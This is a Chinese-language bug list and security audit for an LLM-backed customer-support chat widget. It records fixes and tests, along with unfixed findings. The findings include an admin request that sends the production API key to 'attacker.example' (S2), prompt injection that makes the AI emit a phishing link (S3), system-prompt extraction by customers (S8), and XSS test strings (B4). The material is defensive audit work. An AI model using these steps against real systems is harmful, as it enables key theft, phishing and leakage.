# Bug 清单

> 已确认的 bug。修复后勾选，并写明怎么修的、测试结果。
> 功能上的改进和新需求写在 `TODO.md`，不写在这里。

## 2026-12-04 全代码检查

范围：`backend/*.py`、`js/*.js`、`deploy/`。12 条全部已修复（2026-12-04）。

### 测试结果汇总

| 项目 | 结果 |
|---|---|
| 全部自动测试（`pytest`） | **296 passed**（修复前 267 条，本次新增 29 条，原有测试全部通过） |
| 新增测试 | `test_engine.py` 15 条（B1・B2・B11）、`test_agent.py` 5 条（B3・B4）、`test_api.py` 9 条（B7～B11） |
| 修复前是否能复现 | B1～B4：修复前用脚本跑出错误结果；B8・B9・B11：换回旧实现再跑，确认会出错（数字见各条）；B5・B6・B10・B12：读代码确认，修复后在浏览器或测试里确认 |
| 浏览器确认（临时数据库，端口 8001） | B5・B6・B12 通过（见各条） |

### 正常使用中就会遇到

- [x] **B1 英文单词里的 "hi" 被当成打招呼**
  - 位置：`engine.py` `INTENTS` 的 greeting 关键词 `"hi"`；`_classify` 原来按「是否包含」判断
  - 现象：「white の手袋はありますか」「shipping は何日？」被判为「挨拶」，只回一句问候
  - 修复：新增 `engine.keyword_in()`。只由英文字母、数字组成的关键词，必须作为完整单词出现才算命中；日文、中文仍按包含判断
  - 测试：`test_b1_hi_inside_word_is_not_greeting`（white / shipping / thin / chiyoda 4 例都不再判为挨拶）、`test_b1_real_greeting_still_detected`（hi / Hi! / hello / 「hi、送料を教えて」/ こんにちは 仍判为挨拶）、`test_b1_keyword_in` → **通过**

- [x] **B2 邮箱写在句子里，本人确认失败**
  - 位置：`engine.py` 等待邮箱时，整句话被当作邮箱；`main._update_verified` 也用整句比对
  - 现象：「メールは tanaka@example.com です」→「一致しませんでした」，并用掉 1 次尝试
  - 修复：新增 `engine.extract_email()`（先把全角转半角，再取出句子里的第一个邮箱）。上面两处都改成用取出的邮箱比对。全角「＠」也能识别为邮箱输入
  - 测试：`test_b2_email_inside_sentence_verifies`（4 例：句中、后面紧接日文、全角、大写加空格，全部通过本人确认）、`test_b2_wrong_email_in_sentence_still_fails`（句中写错的邮箱仍判为不一致，并计 1 次）、`test_b2_extract_email` → **通过**。修复过程中，测试发现全角「＠」原来不算邮箱输入，已一起修复

- [x] **B3 AI 回答里的链接把后面的日文也包进去**
  - 位置：`agent.render_llm_text`
  - 修复：网址只匹配 ASCII 字符，不包含括号；句末的 `.,;:!?` 不算进网址
  - 测试：`test_b3_url_stops_at_japanese`、`test_b3_trailing_punctuation_and_brackets_not_in_url`、`test_b3_query_string_kept` → **通过**。原有的 XSS 测试（`test_agent.py`）也全部通过

- [x] **B4 Markdown 链接显示混乱**
  - 位置：`agent.render_llm_text`
  - 修复：先对全文转义，再把 `[文字](https://…)` 转成 `<a>`。只认 http / https 链接
  - 测试：`test_b4_markdown_link`（输出与预期完全一致）、`test_b4_markdown_link_is_safe`（`javascript:` 不会变成链接；文字里的 `<img onerror>`、网址里的 `"onmouseover=` 都被转义）→ **通过**

### 特定条件下出现

- [x] **B5 页面长时间开着不动，之后发不出消息**
  - 位置：`main.purge_old_sessions` 会删除旧会话；`js/app.js` 收到 404 时不换新会话
  - 修复：`app.js` 发消息时如果收到 404，就新建会话、重发一次，并提示「前回の会話の有効期限が切れたため、新しい会話としてお受けしました」。为此 `api()` 抛出的错误带上 `status`
  - 测试（浏览器）：先发一条消息，再用管理 API 删掉这个会话（模拟自动删除），然后再发「いつ発送されますか？」→ 显示上面的提示和正常回答，`sessionStorage` 换成新的会话 ID → **通过**

- [x] **B6 「新しい会話」创建失败时沿用旧会话**
  - 位置：`js/app.js` `newConversation`
  - 修复：新增 `createSession()`，失败时把 `sessionId` 清空。发消息前如果没有会话，先重新创建
  - 测试（浏览器）：让第一次 `POST /api/sessions` 失败，点「新しい会話」→ 保存的会话 ID 变成空，不再是旧 ID；接着发消息 → 自动建了新会话，消息存进新会话；旧会话的消息数没变（2 条）→ **通过**

- [x] **B7 接口测试可能用明文 http 发送 API 密钥**
  - 位置：`main.test_settings`
  - 修复：和保存设置一样，只接受 https:// 开头的地址，其他返回 400
  - 测试：`test_b7_settings_test_rejects_http`（http 地址返回 400，且没有调用 AI；https 地址照常调用）→ **通过**

- [x] **B8 客户评价和管理员处理同时发生时互相覆盖**
  - 位置：`main.feedback`、`main._set_review`（原来都是读出整个 `meta` 再整体写回）
  - 修复：改用 SQLite 的 `json_set` / `json_remove`，一条 UPDATE 只改 `feedback` 或 `review` 这一个键
  - 测试：`test_b8_feedback_and_review_concurrent`（20 条消息，评价和处理同时用 40 个线程写入，两个键都留下、其他键也不丢）、`test_b8_feedback_unknown_message_404` → **通过**
  - 换回旧实现再跑同样的场景：**20 次中有 14 次丢掉了其中一个键**

### 影响很小

- [x] **B9 每日 AI 调用上限可能超出几次**
  - 位置：`main.consume_daily_llm_quota`（原来先查次数再加一，分成两步）
  - 修复：先 INSERT 拿到写锁，再用一条带条件的 UPDATE（未到上限才加一）；更新 0 行就返回 429
  - 测试：`test_b9_daily_quota_is_atomic`（上限 5，30 个线程同时调用 → 正好成功 5 次，计数为 5）→ **通过**
  - 换回旧实现再跑：**30 次全部成功**（上限是 5）

- [x] **B10 客户中途关闭页面时，记录和计费对不上**
  - 位置：`main._stream_turn`
  - 修复：AI 生成到一半时连接断开（`GeneratorExit`），把已经生成的部分作为 AI 回答保存（`source=llm`，保存原文，`solved=false`），处理流程里记「回答中にお客様が切断（途中まで保存）」。费用已经产生，所以不退回当日计数
  - 测试：`test_b10_stream_disconnect_saves_partial_llm`（收到 2 段后断开 → 保存为「駐車場はございません」，来源 llm，当日计数 1）、`test_b10_stream_disconnect_before_ai_text_keeps_rule`（还没生成任何内容就断开 → 不当作 AI 回答）→ **通过**

- [x] **B11 工单编号可能重复，重复的被静默丢弃**
  - 位置：`engine._make_ticket`、`main._persist_turn`（`INSERT OR IGNORE`）
  - 修复：新增 `engine.new_ticket_id()`，格式为「T + 毫秒时间 + 48 位随机数」。保存时如果编号重复，重新生成编号再存（最多 5 次），仍失败就记错误日志
  - 测试：`test_b11_ticket_ids_unique`（连续生成 2 万个，没有重复）、`test_b11_duplicate_ticket_id_is_renumbered`（故意让编号固定，两个会话转人工 → 2 张工单都保存了，编号不同）→ **通过**
  - 旧的编号生成方式连续生成 2 万个：**有 19,973 个重复**。Windows 的 `time.time_ns()` 精度粗，同一毫秒内后面那段数字基本相同。所以短时间内连续转人工时，这个问题比原先估计的更容易出现

- [x] **B12 旧版 iOS（13 及以前）上挂件不工作**
  - 位置：`js/widget.js` `mobileMQ.addEventListener`
  - 修复：浏览器没有 `addEventListener` 时，改用 `addListener`。管理画面 `js/admin.js` 有同样的写法，也一起改了
  - 测试（浏览器）：在 `/widget-demo` 把 `MediaQueryList.prototype.addEventListener` 设为 undefined，模拟旧 Safari，再重新加载 widget.js → 没有报错，按钮出现，`addListener` 被调用 1 次，点按钮后聊天面板正常打开 → **通过**

### 不算 bug（设计取舍，记录备查）

- 「返品について教えて」这种不带问句形式的说法仍转人工（v8：拿不准时转人工）
- 单独输入电话号码会被当成注文番号，提示「位数不对」
- `load_kb` 每次请求都读一次数据库中的版本号（性能问题，不影响结果）

## 2026-12-04 v12・v13 实施中发现

- [x] **B13 `backend/.env` 里的部分设置不生效**
  - 位置：`main.py` 先 import `llm_usage` 等模块，后读 `backend/.env`；`llm_usage` 在 import 时就读了环境变量
  - 现象：写在 `backend/.env` 里的 `LLM_PRICES_JSON`（v12）被忽略，用的是默认单价。服务器用的 `/etc/ai-support.env`（systemd 直接设成环境变量）不受影响
  - 修复：读完 `.env` 后重新读取 `llm_usage` 的单价和 `notify`（v13）的设置（`llm_usage._load_price_overrides()`、`notify.load_config()`）
  - 测试：用脚本按 `main.py` 的顺序读一个临时 `.env`（含 `SMTP_HOST`、`LLM_PRICES_JSON`）→ 重新读取前 `SMTP_HOST` 为空、单价表里没有该模型，重新读取后两者都生效 → **通过**；全部测试 318 passed

## 2026-12-07 v15・v16 使用中发现

- [x] **B14 AI 回答里显示出 `[[NO_ANSWER]]`，也不出询问表单**
  - 位置：`agent.split_no_answer` / `strip_no_answer_stream` 只认回答**开头**的标记
  - 现象：模型把标记写在回答末尾（例：「商談できますでしょうか」），标记原样显示给客户，回答被算作已解决，不出表单
  - 修复：标记在开头・末尾・中间都去掉并视为「答不了」；流式输出时，末尾可能是标记开头的几个字先不发，确定后再发。提示词也加了「只写在最开头一次」
  - 测试：`test_agent.py` 增加末尾标记（含跨 chunk）的用例 → **通过**；全部测试 378 passed
- [x] **B15 担当者的回答可能永远不显示（客户在两次确认之间发了消息）**
  - 位置：`js/app.js` 的 `pollUpdates` 用「最后显示的消息 id」（`lastId`）调用 `/updates?after=`
  - 现象：担当者回答（id 100）后，下一次确认（`INQUIRY_POLL_SEC`，默认 30 秒）之前客户又发了消息 → AI 回答（id 101）让 `lastId` 变成 101 → `after=101` 再也取不到 id 100，刷新页面前看不到担当者的回答
  - 修复：另用 `agentAfter` 记「担当者的回答取到哪里」，只在取到担当者回答・恢复历史时更新。另外，标签页回到前台时马上确认一次（以前要等下一个间隔）
  - 测试：浏览器里提交询问表单 → 管理端 API 回答 → 确认前客户发「送料はいくら？」→ 下一次确认时担当者的回答显示出来；刷新后担当者的回答只显示 1 条 → **通过**
- [x] **B16 打开聊天窗时，历史消息没有滚到最底下**
  - 现象：恢复历史时，评价按钮・询问表单是在滚动之后才加上的；挂件打开时 iframe 的高度后来才恢复（实测离底部差 97px）
  - 修复：`js/app.js` 的 `scrollToBottom()`（恢复历史后・收到 `ais:open` 时调用）；在看最底部时，窗口大小变了也留在最底部
  - 测试：`/widget-demo` 刷新后恢复历史・关掉再打开 → 都离底部 1px → **通过**

## 2026-12-07 全代码・文档检查

- [x] **B17 `/turn`（非流式）在 AI 回答为空时保存空的回复**
  - 位置：`main.turn`。流式（`/turn/stream`）对「空回答」「只有 `[[NO_ANSWER]]` 标记」有处理，非流式没有
  - 现象：SSE 不可用、回退到 `/turn` 时，AI 只回了标记 → 客户看到空白气泡（但有表单）；AI 回空 → 空白气泡，还算作 AI 回答
  - 修复：与流式相同——只有标记时用定型文（`REFUSAL_REPLY`），空回答时改用规则的兜底回答
  - 测试：`test_api.py::test_turn_llm_empty_answer` → **通过**
- [x] **B18 管理画面「メール通知」的发送记录里，给客户的通知显示成 `reply_notice`**
  - 位置：`js/admin.js` 的 `NTF_KIND` 没有 v15 新加的 `reply_notice` → 显示原始的种类名
  - 修复：加上「お客様への回答のお知らせ」
- [x] **B19 会话搜索里的 `%` `_` 被当作通配符**
  - 位置：`main.list_sessions` 的 `LIKE`（注文搜索 `orders.py` 已经转义，这里漏了）
  - 现象：搜「%」或「_」会匹配所有会话
  - 修复：用 `ESCAPE '!'` 转义；测试加在 `test_api.py` 的分类筛选用例里 → **通过**

- [x] **B20 一个会话有多张工单时，工单列表的「回复数」重复计算**
  - 位置：`main.TICKET_COLS` 的 `replies` / `last_reply_at`：数的是「工单创建后」同一会话里的全部担当者回答
  - 现象：同一会话提交了 2 次询问 → 第 2 张工单之后的回答，第 1 张也算进去（回复数・最后回复时间都不对）
  - 修复：只数到同一会话下一张工单创建之前（`_TICKET_REPLY`）
  - 测试：`test_api.py::test_ticket_replies_not_double_counted`（换回旧条件会失败）→ **通过**
- [x] **B21 监视画面：选「👎 あり（未対応）」时，旁边显示「未対応 2」，列表却是空的**
  - 位置：`js/admin.js` 的改善候補角标（`#gap-open-n`）始终显示 👎 和「答不了的问题」的合计，不跟着筛选条件变
  - 现象：2026-12-08 实际数据中，2 件都是「答不了的问题」、👎 是 0 件 → 看起来像筛选坏了（数据和筛选本身没有错）
  - 修复：`/api/admin/stats` 增加 `unanswered_open`；角标按所选条件显示（👎 未対応 / 👎 总数 / 答えられず 未対応 / 合计），鼠标悬停显示各种类的件数
  - 测试：`test_sessions_gap_filters_and_stats` 加 `unanswered_open` 的断言 → **通过**；浏览器里切换 5 个选项，角标依次为「未対応 2」「未対応 2」「👎 未対応 0」「👎 2」「答えられず 未対応 2」→ **通过**

删掉的冗余代码：`css/style.css` 的 `.avatar.big`（没有地方用）；brand 的 `workHours` / `email`（`main._brand_from_kb`・`engine._DEFAULT_BRAND`，没有地方读）；分类关键词里重复的「商品」；同义词里映射到自己的 `"介護": "介護"`。
文档：`notify.py` 的说明里 Google Workspace 设置的位置改为 `mail-notification.md`；`architecture.md` 里「客户画面每 30 秒确认」改为当前的可变间隔。
冗余・过时文档（同日处理）：删除 `human-handover-requirements.md`（不采用的实时人工要件，可从 git 历史找回），去掉 README・CLAUDE.md 的链接；`classification-and-rules.md` 删掉旧的 6 分类表，改为指向 `classification-requirements.md`，函数名改为 `categorize()`；`TODO.md` 更新已被 v15・v16 解决的部分（#5・#21・#22・#23）、测试条数、方案 A 的记录位置。

## 2026-12-04 安全检查

范围：`backend/*.py`、`js/*.js`、`deploy/`。没有严重漏洞。S1～S4 已用脚本重现（结果见各条）。**全部未修复。**

### 中等风险

- [ ] **S1 本人确认的「最多 3 次」可以无限重来**
  - 位置：`engine.py` 的 `emailTries`（只记在这一轮的 `pending` 里）
  - 问题：3 次失败被拒绝以后，再发一次订单号，就从 0 开始重新计数。新建会话也会重新计数
  - 重现：`100001` 输错邮箱 3 次 →「ご本人確認ができませんでした」→ 再发「100001 の配送状況を教えて」→ 又要求输入邮箱，可以继续试
  - 影响：知道别人订单号的人（例如看到了快递单），可以一直猜邮箱，只受频率限制约束（每个 IP 每分钟 40 次）。猜中就能看到订单内容
  - 修复方向：在 DB 里按「订单号」和「IP」分别累计失败次数（例如 24 小时内最多 5 次），不按这一轮对话计数
  - 2026-12-04 部分修复（v14）：失败次数改为按会话累计（`sessions.order_fails`），同一会话里重新开始查询不再归零。新建会话仍会归零，按订单号・IP 累计还没做

- [ ] **S2 生产环境里，管理员仍能把 API 密钥发到任意地址**
  - 位置：`main.test_settings`、`main.save_settings`
  - 问题：按设计，生产环境的密钥只放在环境变量里，页面上不能看也不能改。但「接口地址」仍可在页面修改
  - 重现（`APP_ENV=production`，密钥只在环境变量）：
    - `POST /api/admin/settings/test` 传入 `{"base_url": "https://attacker.example"}` → 环境变量里的密钥发到了这个地址
    - `PUT /api/admin/settings` 也能把这个地址保存下来
  - 影响：管理员登录状态被盗时，对方能拿到密钥；保存地址以后，所有客户对话也都会经过对方的服务器
  - 修复方向：生产环境不允许在页面上修改接口地址，只能用环境变量 `ANTHROPIC_BASE_URL` 设置。接口测试也只用当前的地址

- [ ] **S3 AI 回答里可以出现任意外部链接**
  - 位置：`agent.render_llm_text`
  - 问题：客户在提问里夹带指令，就能诱导 AI 输出指定网址，在官方客服窗口里显示成可点击的链接
  - 重现：`render_llm_text("ログインはこちら https://iimono-co-jp.evil.example/login から")` → 转成了 `<a href=…>`
  - 影响：可以拿来做钓鱼（例如截图冒充「官方客服给的登录地址」）。这条链接也会存进会话记录，管理员在后台点开同样有风险
  - 修复方向：只把允许的域名（`iimono.co.jp` 及其子域名）转成链接，其他网址只显示为文字。管理画面的 `sanitizeHtml` 也用同样的规则

- [ ] **S4 不设 `APP_ENV` 就会以开发模式运行**
  - 位置：`main.py` `APP_ENV = os.environ.get("APP_ENV", "development")`
  - 问题：默认是开发模式。部署模板里写了 `APP_ENV=production`，正常部署没有问题，但如果漏设，以下内容全部会公开：
    - 只要输入订单号，回答里就会显示该订单的邮箱，本人确认等于不存在
    - 演示订单会写入数据库
    - `/docs` 接口文档对外开放
    - API 密钥可以存进数据库
  - 重现：`demo_hints=True` 时输入「100001 の配送状況を教えて」→ 显示「（デモ用：tanaka@example.com）」
  - 修复方向：反过来判断，只有显式设置 `APP_ENV=development` 才算开发模式；或者监听地址不是 127.0.0.1 时拒绝以开发模式启动

### 低风险 / 提示

- [ ] **S5 每日 AI 次数上限是所有人共用的**
  - `LLM_DAILY_LIMIT`（默认 2000）是全体共享的。有人换几个 IP 就能把当天额度用完，之后正常客户只能拿到规则回答。费用不会超支
  - 修复方向：再加一个按 IP 的每日上限

- [ ] **S6 退出登录不会让登录凭证失效**
  - 管理 cookie 只带签名和到期时间，服务器不记录。退出只删除了浏览器里的 cookie，被盗的 cookie 在剩下的 12 小时内仍然有效。只有修改密码或 `SECRET_KEY` 才能让它立即失效
  - 修复方向：在 DB 里记录登录会话，退出时删除

- [ ] **S7 缺少两个响应头**
  - 管理 API 的返回没有 `Cache-Control: no-store`，含个人信息的数据（会话、订单）可能留在公用电脑的浏览器缓存里
  - Nginx 没有设置 HSTS（`Strict-Transport-Security`）

- [ ] **S8 客户可以套出系统提示**
  - 系统提示里包括手动登录的 FAQ（「店舗からの最新情報」），客户可以用提问的方式让 AI 说出来
  - 处理：不改代码。手动 FAQ 里不要写内部信息（在管理画面的说明里提醒）

### 检查过、没有问题的部分

- **SQL 注入**：所有 SQL 都用参数传值（动态部分只拼接固定的字符串）
- **XSS**：服务器端 `engine.escape` / `render_llm_text` 先转义；前端用 `escapeHtml` / `esc`；管理画面再用 `sanitizeHtml` 过滤一遍；另外有 CSP（不允许内联脚本）兜底
- **CSRF**：管理 cookie 设了 `SameSite=Strict`，接口只接收 JSON，也没有开 CORS
- **伪造 IP**：uvicorn 0.54 取 X-Forwarded-For 最右侧、不在信任列表里的地址，伪造无效
- **挂件**：`widget.js` 和 iframe 之间的消息都校验了来源；只有 `/` 可以被嵌入
- **订单号是否存在**：存在与不存在的订单号得到相同的回答，无法借此试探
- **发给 AI 的内容**：AI 没有调用工具的能力，发过去的邮箱地址会被遮掉
- **部署**：服务用专用用户运行，环境变量文件权限 600，`ProtectSystem=strict`，HTTP 跳转到 HTTPS，备份目录权限 700
